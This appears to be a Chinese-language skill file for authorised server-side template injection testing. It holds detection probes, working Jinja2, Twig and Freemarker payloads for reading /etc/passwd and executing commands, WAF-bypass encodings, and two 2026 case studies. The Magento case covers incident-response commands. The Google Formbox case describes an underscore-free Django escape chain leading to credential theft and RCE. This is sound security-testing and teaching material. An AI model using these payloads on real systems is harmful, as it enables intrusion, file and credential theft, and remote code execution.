---
name: redteam-ssti
description: "SSTI 服务端模板注入测试 — Jinja2/Twig/Freemarker/Velocity/Thymeleaf/Django 引擎。授权安全测试使用。"
version: 1.2.0
author: Hermes Agent (inspired by VulnClaw redteam-ssti-detail-pack)
license: MIT
metadata:
  hermes:
    unattended: confirm
    tags: [ssti, template-injection, jinja2, twig, freemarker, velocity, thymeleaf, django, magento, compromise-assessment]
---

# SSTI 服务端模板注入测试

## 漏洞原理

模板引擎将用户输入直接拼入模板，导致模板语法被解析执行。

## 引擎识别

```bash
# 基础探测
curl -s "https://TARGET/page?name={{7*7}}"
# 响应含 49 → Jinja2/Twig

curl -s "https://TARGET/page?name=${7*7}"
# 响应含 49 → Freemarker/Velocity

curl -s "https://TARGET/page?name=<%= 7*7 %>"
# 响应含 49 → ERB/JSP
```

## 各引擎利用

### Jinja2 (Python)
```bash
# 信息收集
{{config}}
{{self.__init__.__globals__}}

# 文件读取
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}

# RCE
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

### Twig (PHP)
```bash
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

### Freemarker (Java)
```bash
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

## WAF 绕过

- 编码：`%7B%7B7*7%7D%7D`
- 分段：`{{7*'7'}}`
- 替代语法：`${7*7}` / `#{7*7}` / `*{7*7}`

## 修复建议

1. 使用沙箱模式渲染模板
2. 禁止用户输入直接拼入模板
3. 使用逻辑-less 模板（Mustache）

## 实战案例：Magento StyleSmuggler（CVE-2026-75650，2026-09）

> 证据源：Sansec 命名披露、The Hacker News、CrowdSec vulntracking、RedEye Security（观测窗口 2026-09-04~13）。

### 案例要点：SSTI 注入点不在 HTTP 参数里

- CVSS 10.0 无认证 RCE；影响 Adobe Commerce 2.4.4~2.4.9 与 Magento Open Source 2.4.6~2.4.9（≤ 2026-aug 构建）。
- 注入点：模板的 `styles` 属性被写入 PHP 代码（存储型注入）；触发点延迟到渲染「Payment Transaction Failed Reminder」邮件模板时执行。
- 对通用 SSTI 心智模型的修正：审计对象不只是「URL/表单参数拼进模板」，而是一切进入模板引擎的存储数据流——配置项、DB 字段、邮件模板变量；污点分析必须追到延迟渲染汇点。
- 2026-07 与 2026-08 的官方补丁均未挡住该注入技术，「fully patched」商店仍被攻破（9/4 起在野利用）→ 厂商补丁不等于免疫，每次绕过披露后要重测既有防御。
- 时间线：9/4 首个在野利用 → 9/7~9/8 hotfix VULN-39341（APSB26-138/146）→ 9/8 CISA KEV（FCEB 截止 9/11）→ 9/9 CrowdSec 检测规则上线。

### 载荷面：Rust ELF 后门 + PHP web shell（双 actor）

1. Rust 编译 Linux 后门：进程伪装为 `[kworker/u:8:0]`、`fc-cache`、`chronyd`；C2 流量伪装成 NTP（UDP/123）时间同步包 → 面向「PHP 恶意软件」的特征库全部失效，需 Linux 主机层 IOC 巡检。
2. PHP dropper：向产品图片缓存目录（`pub/media/catalog/product/cache`）写入可执行任意 PHP 的 web shell。

### 事后入侵排查 SOP（compromise assessment；补丁只是第一步）

```bash
# 1. 进程伪装排查：真实内核线程的 /proc/<PID>/exe 无链接；伪装进程的 exe 指向磁盘 ELF 即为后门
ps aux | grep -E 'kworker/u|fc-cache|chronyd'
ls -l /proc/<PID>/exe

# 2. NTP 形状 C2：UDP/123 上出现非 chronyd/ntpd 进程的流量
ss -tulpn | grep ':123'
tcpdump -ni any 'udp port 123' -c 200   # 观察 payload 是否为正常 NTP 结构

# 3. Magento 专属：静态资源目录中出现 .php 即为异常
find pub/media/catalog/product/cache -name '*.php' -mtime -60
grep -rEl 'eval\(|base64_decode|assert\(|system\(' pub/media/ --include='*.php'

# 4. 模板/邮件持久化排查：styles 属性与邮件模板是否残留注入代码
#    后台 Marketing → Email Templates + core_email_template 表全量审读

# 5. 持久化面：cron 与计划任务
crontab -l; ls -la /etc/cron*; systemctl list-timers --all
```

### 修复两步走（Adobe 官方要求，缺一不可）

1. 按版本应用 VULN-39341 hotfix。
2. 轮换 encryption key——Magento 加密密钥保护支付配置、integration tokens、API 凭据；零日窗口内攻击者可能已读取密文，按「assume the attacker read your secrets」处置。只打补丁不换 key，攻击者仍可用旧 key 解密历史窃取数据。

### 攻防时间差教训

首个利用(9/4) → 厂商 hotfix(9/7) → KEV(9/8) → 通用检测规则(9/9)：红队视角说明 0day 利用窗口必然存在；蓝队视角说明检测不能等规则——NTP 异常外联、静态目录 .php、伪装内核进程三类低依赖 IOC 应进入日常巡检。

### Django SSTI 与 Google Formbox 无下划线逃逸链（案例：services.google.com Formbox SSTI→RCE，2026-12）

> 证据源：Simon Koeck 原始披露（FreeBuf 中文转载 2026-12-08，articles/web/517022）、The Register 报道（至顶科技/腾讯新闻转述 2026-12-09，VRP 赏金 $75,000，11 月下旬修复）。

#### 案例要点：Django 引擎防护过窄 + 读原语到 RCE 的三段链

- 注入点：Formbox（App Engine 应用，路由 `/fb/forms/<name>/` 免认证 GET/POST）把表单答案编译为 Django 模板——HTML 转义挡住引号但挡不住模板语法（`{{ 6|add:7 }}`→`13` 一步确诊；错误页保留输入即理想测试台）。
- 转义绕过：应用自带 `csp_render` 自定义标签库，`{% render_csp form.data.payload %}` 把第二个 POST 参数编译成全新未转义模板并带完整上下文——审计时要枚举应用注册的自定义标签库，它们常提供「二次渲染」汇点。
- 无下划线逃逸：Django 只屏蔽 `_` 前缀与 `alters_data` 方法；`form.renderer.engine.engine.dirs.0`（pathlib.Path）→ `.iterdir` 生成器 → `.gi_frame.f_globals.sys.modules`，全程无下划线，直通所有已加载模块。Jinja2 的 `__class__.__mro__` 链照搬到 Django 会失效，必须换无下划线路径。
- 读→凭证→写→eval 四段跃迁：`sys.modules` 找 datastore client 触发事务刷新凭据 → `gc.get_objects()` 切片搜 token（token-info 端点核验 scope）→ 用凭据写 Datastore（`form_definition_raw=[]` 时存储的 `form_definition` 进 `eval()`）→ `lambda+__import__+元组` 表达式完成 RCE（uid=99/gid=99 证实跑在 www.google.com）。
- 影响面：google-formbox@appspot.gserviceaccount.com，cloud-platform scope，项目内 58 项权限（Datastore/Cloud Storage/Cloud SQL/K8s secrets/Artifact Registry/部署/SA 操作）；第一方 google3 部署可达 Stubby 内部 RPC（研究者止步验证未调用）。

#### 方法论修正

1. 攻击面发现：受信任域名的 CSP 白名单（如 www.blog.youtube 允许 services.google.com/fb/）是隐藏子应用入口线索——枚举目标域引用的 CSP allowlist 属被动侦察高价值切口。
2. 污点模型扩展：表单「答案值」这类二等输入也会被服务端编译为模板；对每个 POST 字段单独做 `{{6|add:7}}` 差分测试，不能只测首屏回显参数。
3. 多阶段链心态：SSTI 拿到的往往先是读原语；读进程内存（gc）/源码内嵌凭据/云 API token，再借云侧写权限打 eval/反序列化等存储型汇点，是「读→RCE」的标准跃迁路径。
4. 修复验收：正确修复=输入当纯文本（不再渲染）而非加转义；复测时提交 `{{ 6|add:7 }}` 应原样返回。

## 参考资源

- PayloadsAllTheThings SSTI
- HackTricks SSTI
- Sansec StyleSmuggler 披露与 CrowdSec CVE-2026-75650 vulntracking 报告
- Simon Koeck Google Formbox SSTI→RCE 披露（FreeBuf 517022 中文转载 / The Register 2026-12-08）
